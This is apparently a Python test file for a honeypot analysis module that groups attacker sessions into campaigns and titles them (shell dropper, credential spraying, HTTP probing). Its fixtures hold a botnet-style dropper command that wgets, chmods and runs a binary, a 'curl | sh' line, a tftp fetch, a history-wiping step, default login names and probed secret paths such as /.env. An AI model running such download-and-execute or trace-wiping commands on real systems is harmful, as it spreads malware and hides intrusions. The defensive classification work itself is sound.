import campaigns as c


def profile(ip, commands=None, details=None, protocols=("ssh",)):
    p = c.Profile(ip)
    p.commands = dict(commands or {})
    p.raw_commands = len(p.commands)
    p.details = dict(details or {})
    p.protocols = set(protocols)
    return p


def ev(kind, value):
    return {"kind": kind, "value": value}


def test_tools_of_a_dropper_script():
    raw = ["cd /tmp || cd /var/run || cd /mnt", "wget http://198.51.100.7/bins/x86 -O .x86; chmod 777 .x86; ./.x86 ssh.bot",
           "rm -rf .x86; history -c", 'echo -e "\\x41\\x42"', "A=1 /usr/bin/curl -s x | sh", "busybox tftp -g 1.2.3.4"]
    assert c.command_tools(raw) == ["wget", "chmod", "./.x86", "rm", "curl", "sh", "tftp"]


def test_dropper_title_uses_payload_host():
    group = [profile("192.0.2.1", {"wget x": "wget x"}), profile("192.0.2.2")]
    title = c.campaign_title([ev("dl_host", "bins.loader-cdn.example.net")], group, [], [])
    assert title == {"kind": "Shell dropper", "focus": "bins.loader-cdn.example.net"}
    assert c.title_text(title) == "Shell dropper · bins.loader-cdn.example.net"


def test_script_title_lists_tools_not_raw_commands():
    seq = "cd /tmp ; wget http://<host>/bins/x<n> -o .x<n> ; chmod <n> .x<n> ; ./.x<n> ssh.bot ; rm -rf .x<n>"
    raw = {"wget http://<host>/bins/x<n> -o .x<n>": "wget http://198.51.100.7/bins/x86 -O .x86",
           "chmod <n> .x<n>": "chmod 777 .x86", "./.x<n> ssh.bot": "./.x86 ssh.bot", "rm -rf .x<n>": "rm -rf .x86"}
    group = [profile("192.0.2.1", raw, {("cmdseq", "d1"): seq}), profile("192.0.2.2")]
    title = c.campaign_title([ev("cmdseq", "d1")], group, [], [])
    assert title["kind"] == "Shell script"
    assert title["focus"] == "wget, chmod, ./.x86, rm"


def test_long_values_are_shortened():
    host = "a-very-long-subdomain.of.some.payload-distribution.example-cdn.net"
    title = c.campaign_title([ev("dl_host", host)], [profile("192.0.2.1")], [], [])
    assert len(title["focus"]) <= c.TITLE_FOCUS_MAX and title["focus"].startswith("…")
    assert title["focus"].endswith("example-cdn.net")
    assert len(c._short("x " * 80)) <= c.TITLE_FOCUS_MAX


def test_other_kinds():
    group = [profile("192.0.2.1", protocols=("http",)), profile("192.0.2.2", protocols=("http",))]
    assert c.campaign_title([ev("ua", "Mozilla/5.0 zgrab/0.x")], group, [], [])["focus"] == "zgrab"
    assert c.campaign_title([ev("ua", "python-requests/2.31.0")], group, [], [])["focus"] == "python-requests/2.31.0"
    assert c.ua_label("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36") == "Browser UA (Windows)"
    users = [{"value": v} for v in ("root", "admin", "ubnt", "support", "guest")]
    assert c.campaign_title([ev("userset", "d")], group, users, []) == {
        "kind": "Credential spraying", "focus": "root, admin, ubnt +2"}
    paths = [{"value": "/.env"}, {"value": "/wp-login.php"}, {"value": "/.git/config"}]
    assert c.campaign_title([ev("pathset", "d")], group, [], paths) == {
        "kind": "HTTP probing", "focus": "/.env, /wp-login.php +1"}
    assert c.campaign_title([], group, [], []) == {"kind": "Linked activity", "focus": "HTTP"}
